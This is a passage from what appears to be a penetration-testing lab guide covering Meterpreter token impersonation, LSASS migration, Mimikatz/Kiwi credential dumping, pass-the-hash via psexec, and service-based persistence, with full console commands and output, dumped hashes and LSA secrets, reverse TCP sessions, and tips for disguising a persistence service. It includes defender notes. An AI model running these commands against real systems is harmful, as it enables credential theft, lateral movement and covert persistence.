ATTACKDEFENSE\Administrator
NT AUTHORITY\LOCAL SERVICE

Impersonation Tokens Available
========================================
No tokens available
```

Part by part:

- `Loading extension incognito...Success.` means the extension is in memory.
  Nothing was written to disk.
- The `[-] Warning` is not an error. It says that a session not running as
  SYSTEM cannot see every token on the host. Some tokens are only visible
  from a SYSTEM process.
- `Delegation Tokens Available` lists two. `ATTACKDEFENSE\Administrator` is
  the one you want. `NT AUTHORITY\LOCAL SERVICE` is your own token.
- `Impersonation Tokens Available` is empty. That is fine. Delegation tokens
  are the stronger kind.

Put the coat on:

```text
meterpreter > impersonate_token "ATTACKDEFENSE\Administrator"

[+] Delegation token available
[+] Successfully impersonated user ATTACKDEFENSE\Administrator

meterpreter > getuid
Server username: ATTACKDEFENSE\Administrator

meterpreter > hashdump
[-] priv_passwd_get_sam_hashes: Operation failed: Access is denied.
```

`getuid` now says Administrator, and `hashdump` still fails. This is the
subtle part. `impersonate_token` applies an impersonation token to the
session's thread. The SAM read needs a process-level primary token, and the
process is still the one `LOCAL SERVICE` started. The identity changed on
the thread, not in the process.

The fix is migration:

```text
meterpreter > migrate 3544

[*] Migrating from 4704 to 3544...
[*] Migration completed successfully.
meterpreter > hashdump
Administrator:500:aad3b435b51404eeaad3b435b51404ee:
    5c4d59391f656d5958dab124ffeabc20:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:
    31d6cfe0d16ae931b73c59d7e0c089c0:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:
    31d6cfe0d16ae931b73c59d7e0c089c0:::
student:1008:aad3b435b51404eeaad3b435b51404ee:
    bd4ca1fbe028f3c5066467a7f6a73b0b:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:
    58f8e0214224aebc2c5f82fb7cb47ca1:::
```

Migration injects the session into process 3544, which the administrator
owns. The session's token becomes that process's primary token, and the SAM
read succeeds.

How to read a hashdump line:

- The format is `user:RID:LMhash:NThash:::`.
- `aad3b435b51404eeaad3b435b51404ee` is the LM hash of an empty password. It
  is the standard placeholder and it means "no LM hash stored".
- `31d6cfe0d16ae931b73c59d7e0c089c0` is the NT hash of an empty password. It
  belongs to Guest and DefaultAccount, which are disabled.
- `5c4d59391f656d5958dab124ffeabc20` is the Administrator NT hash. That is
  the value you feed to pass-the-hash or to a cracker.
- `bd4ca1fbe028f3c5066467a7f6a73b0b` is the `student` account.
- `58f8e0214224aebc2c5f82fb7cb47ca1` is `WDAGUtilityAccount`, a sandbox
  account Windows creates.

**Useful variations:**

- `list_tokens -g` lists by group, which is how you find a token for the
  Administrators group rather than a named user.
- `rev2self` drops back to the original token.
- `impersonate_token "NT AUTHORITY\SYSTEM"` when a SYSTEM token is in the
  list.
- `use post/windows/escalate/ms10_015_kitrap0d` and similar local exploits
  are the alternative when no token is available.

**Common mistakes and fixes:**

- Stopping after `getuid` shows the new user. Fix: run the command you
  actually need. If it still fails, migrate.
- Reading the "not running as SYSTEM" warning as a failure. Fix: it is a
  limitation notice. You can still impersonate what is listed.
- Forgetting the quotes around `DOMAIN\User`. Fix: the backslash is an
  escape character in the console. Quote the whole token name.
- Migrating into a process owned by the wrong user. Fix: pick a process the
  impersonated user owns. `ps` shows the user column.

**Worked example.** You land as `LOCAL SERVICE`. `hashdump` fails and
`cd Users\Administrator` is denied. You `load incognito`, `list_tokens -u`,
and see a delegation token for `ATTACKDEFENSE\Administrator`. You
impersonate it, `getuid` confirms, and `hashdump` still fails. You migrate
into process 3544 and `hashdump` returns five accounts, including the
Administrator NT hash.

**Lab question angle:** "Which command lists tokens?" Answer:
`list_tokens -u`. "Why does `hashdump` still fail after impersonation?"
Answer: the impersonation is thread-level; migrate into a process owned by
the target user to get a primary token. "What does the LM hash
`aad3b435b51404eeaad3b435b51404ee` mean?" Answer: an empty LM hash, the
standard placeholder.

**Why it works and how defenders stop it:** Windows keeps tokens for active
logons so that services and scheduled tasks can act without a password
prompt. Any process with `SeImpersonatePrivilege` can borrow one. Defenders
limit which accounts hold that privilege, avoid keeping administrator logons
alive on servers, and monitor for token impersonation events.

**Memory aid:** list, impersonate, migrate, then dump.

### 3.18 Mimikatz and Kiwi: Getting to LSASS

**In one line:** Mimikatz reads credentials out of Windows memory, and Kiwi
runs it inside Meterpreter without dropping a file.

**Theory in simple words.** Mimikatz is a Windows post-exploitation tool
written by Benjamin Delpy, known as @gentilkiwi. It extracts plaintext
credentials from memory, password hashes from the local SAM database, and
more. The SAM (Security Account Manager) database is the file on Windows
that stores user passwords and is used to authenticate users both locally
and remotely.

There are two ways to run it. You can upload the pre-built `mimikatz.exe`
and run it from a shell, or, if you have a Meterpreter session on a Windows
target, you can use the built-in Meterpreter extension called Kiwi. Kiwi
executes Mimikatz dynamically on the target without touching the disk, which
is the whole reason it exists.

Analogy: the pre-built tool is a van full of equipment parked outside the
building. Kiwi is the same equipment carried in a coat pocket.

**How it works:**

1. You need a session with enough privilege to open the LSASS process. An
   administrator token usually works; SYSTEM always does.
2. You find the LSASS process ID with `pgrep lsass`.
3. You migrate into it, so the session lives inside the process that holds
   the credentials.
4. `load kiwi` loads the extension into the session.
5. `creds_all` runs the full Mimikatz credential sweep.
6. `lsa_dump_sam` and `lsa_dump_secrets` read the two other stores.

**Hands-on: scan, exploit, migrate to LSASS.**

The setup:

```text
msf6 > workspace -a Mimikatz
msf6 > setg RHOSTS 10.2.16.222
msf6 > db_nmap -sV 10.2.16.222
```

The scan:

```text
[*] Nmap: PORT     STATE SERVICE       VERSION
[*] Nmap: 80/tcp   open  http          BadBlue httpd 2.7
[*] Nmap: 135/tcp  open  msrpc         Microsoft Windows RPC
[*] Nmap: 139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
[*] Nmap: 445/tcp  open  microsoft-ds?
[*] Nmap: 3389/tcp open  ms-wbt-server Microsoft Terminal Services
[*] Nmap: 5357/tcp open  http          Microsoft HTTPAPI httpd 2.0
```

Port 80 runs BadBlue, an old Windows web server. Port 5357 is the Web
Services on Devices endpoint, which Windows uses for discovery. The rest is
the usual Windows surface.

The module search:

```text
msf6 > search badblue 2.7

   #  Name                                  Rank   Check
   -  ----                                  ----   -----
   0  exploit/windows/http/badblue_passthru  great  No
```

The module's full path is `exploit/windows/http/badblue_passthru`, its
disclosure date is 2007-12-10, and its description is "BadBlue 2.72b
PassThru Buffer Overflow". A rank of `great` means it is reliable when it
applies.

The target list, from tab completion:

```text
set target 0  set target BadBlue\ 2.72b\ Universal
set target 1  set target BadBlue\ EE\ 2.7\ Universal
```

Two targets: the 2.72b build and the EE 2.7 build. The scan said 2.7, so:

```text
msf6 exploit(windows/http/badblue_passthru) >
set target BadBlue\ EE\ 2.7\ Universal
target => BadBlue EE 2.7 Universal

msf6 exploit(windows/http/badblue_passthru) > exploit

[*] Started reverse TCP handler on 10.10.5.2:4444
[*] Trying target BadBlue EE 2.7 Universal...
[*] Sending stage (175174 bytes) to 10.2.16.222
[*] Meterpreter session 1 opened (10.10.5.2:4444 -> 10.2.16.222:50108)
```

The stage is 175174 bytes, the standard 32-bit Windows Meterpreter stage for
this build. The session is already an administrator:

```text
meterpreter > getuid
Server username: ATTACKDEFENSE\Administrator
```

Then the move that matters:

```text
meterpreter > pgrep lsass
792

meterpreter > migrate 792
[*] Migrating from 4944 to 792...
[*] Migration completed successfully.

meterpreter > sysinfo
Computer        : ATTACKDEFENSE
OS              : Windows 2016+ (10.0 Build 17763).
Architecture    : x64
System Language : en_US
Domain          : WORKGROUP
Logged On Users : 1
Meterpreter     : x64/windows
```

Part by part:

- `pgrep lsass` returns 792. `pgrep` matches on the process name, so you do
  not have to read the whole `ps` table.
- `migrate 792` moves the session into LSASS. The `Migrating from 4944`
  line names the process you left.
- `sysinfo` now reports `Meterpreter : x64/windows`, where the session
  started as a 32-bit payload. Migrating into a 64-bit process upgraded the
  session's architecture, which is a useful side effect.

Migrating into LSASS is the standard move for credential theft, and it
carries a risk: LSASS is critical. If the process crashes, Windows reboots.
In a lab that is an inconvenience. On an engagement it is an outage, so
confirm the target is not production before you do it.

**Useful variations:**

- `load kiwi` then `help` lists every Kiwi command.
- `creds_all` is the sweep. `creds_msv`, `creds_wdigest`, and
  `creds_kerberos` run one store each.
- `kiwi_cmd "sekurlsa::logonpasswords"` runs a raw Mimikatz command through
  Kiwi when the wrapper does not expose it.
- `mimikatz_command -f sekurlsa::logonpasswords` is the older form of the
  same thing.

**Common mistakes and fixes:**

- Running `creds_all` as a plain user. Fix: LSASS will not open. You need an
  administrator token or SYSTEM.
- Migrating to LSASS on a production server without warning. Fix: it can
  crash the host. Confirm scope first.
- Forgetting that `pgrep` matches a substring. Fix: `pgrep lsass` can match
  more than one process. Check the PID against `ps`.
- Expecting plaintext passwords on a modern Windows. Fix: WDigest caching is
  off by default, so the wdigest section will be null. Block 3.19 explains
  this.

**Worked example.** You scan 10.2.16.222, see BadBlue 2.7 on port 80, and
run the matching module with the EE 2.7 target. Session 1 opens as
`ATTACKDEFENSE\Administrator`. You run `pgrep lsass`, get 792, migrate into
it, and confirm with `sysinfo` that the session is now x64. `load kiwi` and
`creds_all` are the next block.

**Lab question angle:** "Which process holds the credentials?" Answer:
LSASS. "Which command finds its PID?" Answer: `pgrep lsass`. "What does Kiwi
do differently from mimikatz.exe?" Answer: it runs Mimikatz in memory
through Meterpreter, without writing a file to disk.

**Why it works and how defenders stop it:** LSASS keeps credential material
in memory so that single sign-on works. Any process that can open LSASS with
the right access can read it. Defenders enable Credential Guard, which puts
LSASS secrets in a virtualised container, restrict who can debug LSASS, and
alert on unexpected processes opening a handle to it.

**Memory aid:** find lsass, move into lsass, load kiwi.

### 3.19 Reading Mimikatz Output

**In one line:** `creds_all` gives you hashes from memory, `lsa_dump_sam`
gives you the SAM, and `lsa_dump_secrets` gives you the keys that protect
everything else.

**Theory in simple words.** Mimikatz reads three different stores, and each
one answers a different question:

- The MSV store in LSASS memory holds the NTLM hash and the SHA1 hash of each
  logged-on account. The NTLM hash is what pass-the-hash uses.
- The WDigest store would hold plaintext passwords, but Windows stopped
  caching them by default after Windows 8.1 and Server 2012 R2.
- The Kerberos store holds tickets, which matter in a domain. In a workgroup
  with local accounts, it is empty.
- The SAM database holds the local account hashes, encrypted with the SysKey.
- The LSA secrets hold keys the system uses for its own protection, such as
  the DPAPI system key and the machine's NL$KM key.

Analogy: three locked drawers. One holds copies of everyone's key, one holds
a notebook that used to have passwords written in it, and one holds the
master key that locks the other two.

**How it works:**

1. `creds_all` runs the MSV, WDigest, and Kerberos collectors in one pass.
2. Each collector prints a table with a header naming the store.
3. `lsa_dump_sam` reads the SAM and prints the SysKey, the SAMKey, and one
   block per RID.
4. `lsa_dump_secrets` reads the LSA secrets and prints each secret with its
   current and old values.
5. You match the hashes across outputs to confirm they are the same account.

**Hands-on: the three outputs.**

The memory sweep:

```text
meterpreter > creds_all

[+] Running as SYSTEM
[*] Retrieving all credentials

msv credentials
===============

Username       Domain         NTLM
--------       ------         ----
Administrator  ATTACKDEFENSE  e3c61a68f1b89ee6c8ba9507378dc88d

wdigest credentials
===================

Username       Domain         Password
--------       ------         --------
(null)         (null)         (null)
ATTACKDEFENSE$ WORKGROUP      (null)
Administrator  ATTACKDEFENSE  (null)

kerberos credentials
====================

Username       Domain         Password
--------       ------         --------
(null)         (null)         (null)
Administrator  ATTACKDEFENSE  (null)
attackdefense$ WORKGROUP      (null)
```

Part by part:

- `[+] Running as SYSTEM` confirms the session has the token it needs. If
  this line is missing, the output will be thin.
- `msv credentials` is the useful table. `NTLM` is the hash that
  pass-the-hash accepts. `SHA1` is a second hash of the same password, useful
  for matching but not for authentication.
- `wdigest credentials` lists the accounts but every password is `(null)`.
  That is expected on Windows 2016. The plaintext cache is disabled by
  default, so there is nothing to read.
- `kerberos credentials` is also all null. This host is in a WORKGROUP, not
  a domain, so there are no Kerberos tickets for a local account.
- The `$` suffix marks a machine account. `ATTACKDEFENSE$` and
  `attackdefense$` are the computer's own account, not a person.

The SAM:

```text
meterpreter > lsa_dump_sam
[+] Running as SYSTEM
[*] Dumping SAM
Domain : ATTACKDEFENSE
SysKey : 377af0de68bdc918d22c57a263d38326
Local SID : S-1-5-21-3688751335-3073641799-161370460

SAMKey : 858f5bda5c99e45094a6a1387241a33d

RID : 000001f4 (500)
User : Administrator
Hash NTLM: e3c61a68f1b89ee6c8ba9507378dc88d

RID : 000001f5 (501)
User : Guest

RID : 000001f7 (503)
User : DefaultAccount

RID : 000001f8 (504)
User : WDAGUtilityAccount
Hash NTLM: 58f8e0214224aebc2c5f82fb7cb47ca1

RID : 000003f0 (1008)
User : student
Hash NTLM: bd4ca1fbe028f3c5066467a7f6a73b0b
```

How to read it:

- `SysKey` is the boot key that encrypts the SAM. `SAMKey` is the key
  derived from it for this dump. Together they are what offline tools need
  to decrypt the SAM file.
- `Local SID` is the machine's SID. Every local account SID starts with it.
- Each `RID` block is one account. The hex value in brackets is the decimal
  RID. 500 is Administrator, 501 is Guest, 503 is DefaultAccount, 504 is
  WDAGUtilityAccount, and 1008 is the first ordinary account created.
- Guest and DefaultAccount have no `Hash NTLM` line because they have no
  password set.
- The Administrator hash `e3c61a68f1b89ee6c8ba9507378dc88d` is the same value
  `creds_all` printed. Two independent stores, one answer, which is how you
  confirm a hash is real.

The LSA secrets:

```text
meterpreter > lsa_dump_secrets
[+] Running as SYSTEM
[*] Dumping LSA secrets
Domain : ATTACKDEFENSE
SysKey : 377af0de68bdc918d22c57a263d38326

Local name : ATTACKDEFENSE ( S-1-5-21-3688751335-3073641799-161370460 )
Domain name : WORKGROUP

Policy subsystem is : 1.18
LSA Key(s) : 1, default {47980b9c-8bd1-89c9-bfb5-0c4fca25e625}
  [00] {47980b9c-8bd1-89c9-bfb5-0c4fca25e625}
       247e7be223db5e50291fc0fcec276ff8
       236c32a8a6183c5a0d0b6b044590ce06

Secret : DPAPI_SYSTEM
cur/hex : 01 00 00 00 34 5e 65 80 f9 04 a4 8c a5 0e 6c 74
          6c d2 c3 b8 8e 7a ca c3 a3 3b 0e 6e 0a 64 f3 12
          fc c7 92 67 a3 2f d5 d1 e4 41 33 ac
full: 345e6580f904a48ca50e6c746cd2c3b8
      8e7acac3a33b0e6e0a64f312fcc79267
      a32fd5d1e44133ac
m/u : 345e6580f904a48ca50e6c746cd2c3b8 /
      a33b0e6e0a64f312fcc79267a32fd5d1e44133ac
old/hex : 01 00 00 00 c1 3a 28 e3 94 7b 64 5d 94 29 b4 c9
          1c 9b 0c b1 b6 5a aa 2c 34 4d ee ed 86 74 0f 12
          25 37 8c 38 69 b3 b4 53 b6 37 86 44
full: c13a28e3947b645d9429b4c91c9b0cb1
      b65aaa2c344deeed86740f1225378c38
      69b3b453b6378644

Secret : NL$KM
cur/hex : 8d d2 8e 67 54 58 89 b1 c9 53 b9 5b 46 a2 b3 66
          d4 3b 95 80 92 7d 67 78 b7 1d f9 2d a5 55 b7 a3
          61 aa 4d 86 95 85 43 86 e3 12 9e c4 91 cf 9a 5b
          d8 bb 0d ae fa d3 41 e0 d8 66 3d 19 75 a2 d1 b2
```

How to read it:

- `Policy subsystem is : 1.18` is the LSA policy version for this build.
- `LSA Key(s)` is the key that encrypts the secrets, with its GUID.
- `Secret : DPAPI_SYSTEM` is the key that protects user and system secrets
  through the Data Protection API. If you can decrypt DPAPI blobs, you can
  read saved browser passwords and other protected data.
- `cur/hex` is the current value, `old/hex` is the previous one. Both are
  kept so that data encrypted with the old key still decrypts.
- `full:` is the same bytes concatenated, and `m/u:` splits them into the
  machine half and the user half. The hex is broken into groups here to fit
  the page; the console prints each value on one line.
- `Secret : NL$KM` is the machine's secret key, used for cached domain
  credentials. On a workgroup host it is still present.

**Useful variations:**

- `creds_msv` runs only the MSV collector, which is faster when you only
  want NTLM hashes.
- `lsa_dump_sam` output can be saved and fed to a cracker, but the hashes
  are already in the format pass-the-hash needs.
- `kiwi_cmd "lsadump::secrets"` runs the raw Mimikatz command when you want
  options the wrapper does not expose.

**Common mistakes and fixes:**

- Reading the null wdigest passwords as a failed dump. Fix: the cache is off
  by default on modern Windows. The MSV hashes are the real result.
- Confusing the SHA1 column with the NTLM column. Fix: pass-the-hash uses
  NTLM. SHA1 is for matching.
- Treating the machine account `ATTACKDEFENSE$` as a user. Fix: the `$`
  suffix marks a computer account.
- Assuming the SAM and the memory dump will disagree. Fix: they should
  match. If they do not, one of the two reads was partial.

**Worked example.** You migrate into LSASS and run `creds_all`. The MSV table
gives you the Administrator NTLM hash `e3c61a68f1b89ee6c8ba9507378dc88d`.
`lsa_dump_sam` prints the same hash under RID 500, which confirms it.
`lsa_dump_secrets` gives you the DPAPI system key, which is what you would
need to decrypt saved credentials on disk. The wdigest and kerberos tables
are null, and you know why.

**Lab question angle:** "Which Mimikatz command dumps the SAM?" Answer:
`lsa_dump_sam`. "Why are the wdigest passwords null?" Answer: WDigest
plaintext caching is disabled by default on modern Windows. "What does the
SysKey do?" Answer: it encrypts the SAM database.

**Why it works and how defenders stop it:** the credentials have to be
readable by the system to be used, so they exist in memory and in encrypted
stores. Mimikatz reads them with the system's own keys. Defenders enable
Credential Guard, disable WDigest caching explicitly, rotate the machine
account password, and treat a DPAPI key leak as a full compromise of every
protected secret on the host.

**Memory aid:** memory gives hashes, SAM gives accounts, secrets give keys.

### 3.20 Pass-the-Hash with psexec

**In one line:** pass-the-hash logs in with the NTLM hash instead of the
password, and psexec turns that login into a SYSTEM session.

**Theory in simple words.** Pass-the-hash is an exploitation technique that
captures or harvests NTLM hashes or clear-text passwords and uses them to
authenticate with the target legitimately. The hash is not cracked. It is
replayed. Windows accepts the NTLM hash as proof of the password, so a
32-character hex string is as good as the password itself.

The PsExec module authenticates over SMB with those credentials. It then
uploads a service binary, creates a service, and starts it. Because a Windows
service runs as SYSTEM, the session you get is SYSTEM, not the user you
authenticated as.

Analogy: a key card that opens the door even though you never saw the
password that programmed it.

**How it works:**

1. You have an NTLM hash from `hashdump`, `creds_all`, or `lsa_dump_sam`.
2. `use exploit/windows/smb/psexec` loads the module.
3. `set SMBUser` names the account the hash belongs to.
4. `set SMBPass` takes the hash in the form `LMhash:NThash`.
5. `exploit` authenticates over SMB, uploads the payload, and creates a
   service.
6. The service starts as SYSTEM and runs the payload.
7. The handler catches a Meterpreter session.

**Hands-on: replay the Administrator hash.**

```text
msf6 exploit(windows/smb/psexec) > set SMBUser Administrator
SMBUser => Administrator

msf6 exploit(windows/smb/psexec) > set SMBPass
aad3b435b51404eeaad3b435b51404ee:e3c61a68f1b89ee6c8ba9507378dc88d
SMBPass => aad3b435b51404eeaad3b435b51404ee:e3c61a68f1b89ee6c8ba9507378dc88d

msf6 exploit(windows/smb/psexec) > exploit

[*] Started reverse TCP handler on 10.10.5.2:4444
[*] 10.2.29.165:445 - Connecting to the server...
[*] 10.2.29.165:445 - Authenticating to 10.2.29.165:445 as user
    'Administrator'...
[*] 10.2.29.165:445 - Selecting PowerShell target
[*] 10.2.29.165:445 - Executing the payload...
[+] 10.2.29.165:445 - Service start timed out, OK if running a
    command or non-service executable...
[*] Sending stage (200262 bytes) to 10.2.29.165
[*] Meterpreter session 2 opened (10.10.5.2:4444 -> 10.2.29.165:49990)
```

Part by part:

- `SMBPass` takes two hashes separated by a colon. The first is the LM hash,
  and `aad3b435b51404eeaad3b435b51404ee` is the placeholder for "no LM hash".
  The second is the NTLM hash from block 3.19.
- `Connecting to the server` is the SMB connection to port 445.
- `Authenticating ... as user 'Administrator'` is the hash being accepted.
  If the hash were wrong, the run would stop here with a login failure.
- `Selecting PowerShell target` is the module choosing how to run the
  payload. psexec has several targets, and the PowerShell one avoids writing
  a service binary in some configurations.
- `Service start timed out, OK if running a command or non-service
  executable` is a `[+]` line, not an error. The service control manager
  reported a timeout while the payload was already running.
- `Meterpreter session 2 opened` is the result. The session runs as SYSTEM
  because the service does.

**Useful variations:**

- `set SMBPass <password>` with a plaintext password works too. The module
  accepts either form.
- `set SMBDomain WORKGROUP` when the account is local and the target is in a
  domain.
- `set target` lists the psexec variants. Native upload, MOF upload, and
  PowerShell differ in what they write to disk.
- `use exploit/windows/smb/psexec_psh` is the PowerShell-only variant.

**Common mistakes and fixes:**

- Putting only the NTLM hash in `SMBPass`. Fix: the format is
  `LMhash:NThash`. Use the placeholder for the LM half.
- Using a hash from a different account. Fix: `SMBUser` must match the
  account the hash came from.
- Reading the service timeout as a failure. Fix: look for the session line.
- Expecting the session to run as the authenticated user. Fix: psexec
  creates a service, and services run as SYSTEM.

**Worked example.** You dump hashes from one host and find the local
Administrator hash `e3c61a68f1b89ee6c8ba9507378dc88d`. A second host on the
same subnet reuses the local administrator password. You set `SMBUser
Administrator` and `SMBPass` with the placeholder LM hash and that NTLM
hash, and psexec gives you a SYSTEM session on the second host without ever
knowing the password.

**Lab question angle:** "What format does `SMBPass` expect?" Answer:
`LMhash:NThash`. "Why is the session SYSTEM?" Answer: psexec creates a
service, and services run as SYSTEM. "Does pass-the-hash crack the
password?" Answer: no, it replays the hash.

**Why it works and how defenders stop it:** NTLM authentication accepts the
hash as the secret, so possession of the hash is possession of the password.
Defenders disable NTLM where possible, enable Credential Guard, stop local
account password reuse across machines, and restrict who can create
services.

**Memory aid:** the hash is the password, and the service is SYSTEM.

### 3.21 Persistence on Windows: The Module Landscape

**In one line:** persistence is access that survives a reboot, and MSF has a
module for almost every Windows mechanism that can start a program.

**Theory in simple words.** Persistence consists of the techniques
adversaries use to keep access to systems across restarts, changed
credentials, and other interruptions that could cut off their access. Gaining
an initial foothold is not enough. You need to set up and maintain persistent
access to your targets.

Windows offers many ways to start a program automatically: registry Run keys,
services, scheduled tasks, WMI event subscriptions, startup folders, and
image file execution options. Each one has a module, and each one leaves a
different trace.

Analogy: a spare key hidden somewhere on the property. The lock is unchanged,
but there is now a second way in that survives you leaving.

**How it works:**

1. You have a session with administrator or SYSTEM rights.
2. `search platform:windows persistence` lists the modules.
3. You pick a mechanism that fits the target's configuration.
4. You set the payload and the session.
5. The module writes the persistence and starts the payload.
6. You exit the session and catch the new one with a handler.
7. The proof is a session that arrives after the original one is gone.

**Hands-on: find the modules and read the list.**

The setup:

```text
msf6 > setg RHOSTS 10.2.19.11
RHOSTS => 10.2.19.11

msf6 > db_nmap -sV 10.2.19.11
```

The scan shows the familiar Windows profile: 80 HFS 2.3, 135, 139, 445,
3389, and the dynamic RPC range from 49152 to 49163. You exploit HFS, land a
session, and confirm the host:

```text
meterpreter > sysinfo
Computer        : WIN-OMCNBKR66MN
OS              : Windows 2012 R2 (6.3 Build 9600).
Architecture    : x64
Meterpreter     : x64/windows

meterpreter > getuid
Server username: WIN-OMCNBKR66MN\Administrator
```

Then background the session and search:

```text
meterpreter >
Background session 1? [y/N]

msf6 exploit(windows/http/rejetto_hfs_exec) > search
platform:windows persistence
```

The results, with the description column shortened. Every path below is
under `exploit/windows/local/` unless it starts with `gather/` or `manage/`,
which are under `post/windows/`:

| Module | Rank | What it does |
|---|---|---|
| `persistence` | excellent | Registry startup payload |
| `persistence_image_exec_options` | excellent | Silent process exit |
| `persistence_service` | excellent | Persistent service |
| `ps_wmi_exec` | excellent | WMI exec via PowerShell |
| `registry_persistence` | excellent | Registry only |
| `s4u_persistence` | excellent | User-level payload |
| `vss_persistence` | excellent | Volume shadow copy |
| `wmi_persistence` | normal | WMI event subscription |
| `gather/enum_ad_managedby_groups` | normal | AD managed groups |
| `manage/persistence_exe` | normal | Persistent EXE |
| `manage/sshkey_persistence` | good | SSH key |

Part by part:

- `platform:windows` is a search filter. It restricts results to modules
  that run on Windows.
- `persistence` is a free-text term. It matches the module name and the
  description, which is why `enum_ad_managedby_groups` appears: its
  description contains the word.
- `Rank` tells you how reliable the module is. `excellent` means it works
  when the preconditions hold. `normal` and `good` are lower.
- The first seven are exploit modules that install persistence. The last
  three are post modules, and two of them are not persistence at all.

That last point is the trap. A search result is a match on text, not a
recommendation. Read the description before you run the module.

**Useful variations:**

- `search platform:windows persistence type:exploit` removes the post
  modules from the list.
- `search persistence_service` goes straight to the module you want.
- `info <module>` prints the options, the targets, and the description before
  you run anything.

**Common mistakes and fixes:**

- Running the first result because it is first. Fix: read the description.
  `enum_ad_managedby_groups` does not install anything.
- Installing persistence before you have SYSTEM. Fix: most of these modules
  need administrator rights to write a service or a registry key.
- Installing persistence on a host you do not need to keep. Fix: every
  mechanism leaves evidence. Only persist where the engagement calls for it.
- Forgetting to test it. Fix: exit the session and catch the new one. An
  untested persistence mechanism is a guess.

**Worked example.** You land on WIN-OMCNBKR66MN as Administrator. You
background the session and search `platform:windows persistence`. Eleven
results come back. You read the descriptions, discard the gather module, and
choose `persistence_service` because the host allows service creation and
you have the rights to use it.

**Lab question angle:** "What does persistence mean?" Answer: access that
survives restarts, credential changes, and interruptions. "Which search
filter limits results to Windows?" Answer: `platform:windows`. "Why does a
gather module appear in a persistence search?" Answer: the search matches
text in the description.

**Why it works and how defenders stop it:** Windows is designed to start
programs automatically, and every mechanism that does so is a persistence
path. Defenders baseline the autorun locations, alert on new services and
Run keys, and use application control to block unsigned binaries from
starting.

**Memory aid:** persistence is a spare key, and every key leaves a mark.

### 3.22 Persistence with a Service and Catching It Again

**In one line:** the service module writes a payload to disk, registers it as
a Windows service, and the service starts it again after you leave.

**Theory in simple words.** A Windows service is a program the Service
Control Manager starts at boot and can restart on failure. If you can create
a service, you can make Windows start your payload for you, as SYSTEM, every
time the machine boots. That is why service creation is one of the most
reliable persistence mechanisms on Windows.

The module is `exploit/windows/local/persistence_service`. It writes an
executable to a temporary directory, creates a service with a random name,
and points the service at the executable. The service starts immediately,
which is how you get a session during the run.

Analogy: adding your own entry to the building's opening checklist. The
building opens the same way every morning, and your entry is on the list.

**How it works:**

1. You set the payload. The module only accepts staged reverse payloads.
2. You set `SESSION` to the session that will install the service.
3. The module writes the payload executable to a temp path.
4. It creates a service with a random name and a random description.
5. It starts the service, and the payload connects back.
6. You get a new session as SYSTEM.
7. When you exit, the service is still installed, so the next start brings
   the payload back.

**Hands-on: install it, then catch it twice.**

The options:

```text
msf6 exploit(windows/local/persistence_service) > set payload
windows/x64/meterpreter/reverse_tcp
msf6 exploit(windows/local/persistence_service) > show options

Module options (exploit/windows/local/persistence_service):

   Name                 Current Setting  Required  Description
   ----                 ---------------  --------  -----------
   REMOTE_EXE_NAME                       no        The remote victim name
   REMOTE_EXE_PATH                       no        Remote exe path
   RETRY_TIME           5                no        Retry time if shell fails
   SERVICE_DESCRIPTION                   no        The service description
   SERVICE_NAME                          no        The name of service
   SESSION                               yes       The session to run on

Payload options (windows/x64/meterpreter/reverse_tcp):

   Name      Current Setting  Required  Description
   ----      ---------------  --------  -----------
   EXITFUNC  process          yes       Exit technique
   LHOST     10.10.5.2        yes       The listen address
   LPORT     4444             yes       The listen port

Exploit target:

   Id  Name
   --  ----
   0   Windows
```

Every module option is optional except `SESSION`. The blanks mean "pick a
random name and a temp path", which is exactly what you want: a random
service name is harder to spot in a list than `MyBackdoor`.

The first attempt:

```text
msf6 exploit(windows/local/persistence_service) > set SESSION 1
msf6 exploit(windows/local/persistence_service) > exploit

[*] Started reverse TCP handler on 10.10.5.2:4444
[-] Only support for windows meterpreter/shell reverse staged payload
[*] Exploit completed, but no session was created.
```

The payload is `windows/x64/meterpreter/reverse_tcp`, which is staged, so the
error is not about staging. The module's payload check accepts only the
32-bit staged names. The fix is to use the 32-bit payload:

```text
msf6 exploit(windows/local/persistence_service) > set payload
windows/meterpreter/reverse_tcp
msf6 exploit(windows/local/persistence_service) > exploit

[*] Started reverse TCP handler on 10.10.5.2:4444
[*] Running module against WIN-OMCNBKR66MN
[+] Meterpreter service exe written to
    C:\Users\ADMINI~1\AppData\Local\Temp\1\jkXfvof.exe
[*] Creating service REoKeyV
[*] Sending stage (175174 bytes) to 10.2.19.11
[*] Cleanup Meterpreter RC File:
    /root/.msf4/logs/persistence/
    WIN-OMCNBKR66MN_20211125.3247/WIN-OMCNBKR66MN_20211125.3247.rc
[*] Meterpreter session 2 opened (10.10.5.2:4444 -> 10.2.19.11:49202)
```

Part by part:

- `Meterpreter service exe written to` is the payload on disk. `ADMINI~1` is
  the 8.3 short name for `Administrator`, and `Temp\1` is the per-user temp
  directory.
- `Creating service REoKeyV` is the service registration. The name is
  random.
- `Sending stage (175174 bytes)` is the 32-bit stage, matching the payload
  you set.
- `Cleanup Meterpreter RC File` is a resource script the module wrote so you
  can remove the persistence later. Keep that path. It is your cleanup
  instructions.
- `Meterpreter session 2 opened` is the service starting the payload.

The session is SYSTEM, because the service runs as SYSTEM:

```text
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM

meterpreter > exit
[*] Shutting down Meterpreter...
[*] 10.2.19.11 - Meterpreter session 2 closed. Reason: User exit
```

Now the proof. You start a handler with the same payload and the same port:

```text
msf6 exploit(multi/handler) > set LHOST eth1
LHOST => 10.10.5.2
msf6 exploit(multi/handler) > run

[*] Started reverse TCP handler on 10.10.5.2:4444
[*] Sending stage (175174 bytes) to 10.2.19.11
[*] Meterpreter session 3 opened (10.10.5.2:4444 -> 10.2.19.11:49209)
```

Session 3 arrives without you running the exploit again. The service started
the payload. That is persistence, demonstrated rather than assumed.

**Useful variations:**

- `set SERVICE_NAME WindowsUpdateSvc` to blend in. A name that looks like a
  real service is less suspicious than a random string.
- `set REMOTE_EXE_PATH C:\ProgramData\` to choose where the payload lives.
- `set RETRY_TIME 30` to make the service retry a failed connection for
  longer.
- `use exploit/windows/local/registry_persistence` when service creation is
  monitored but registry writes are not.

**Common mistakes and fixes:**

- Using an x64 payload and hitting the payload check. Fix: use
  `windows/meterpreter/reverse_tcp`, the 32-bit staged payload.
- Losing the cleanup RC file path. Fix: copy it from the run output. It is
  how you remove the service later.
- Testing persistence by leaving the session open. Fix: exit the session and
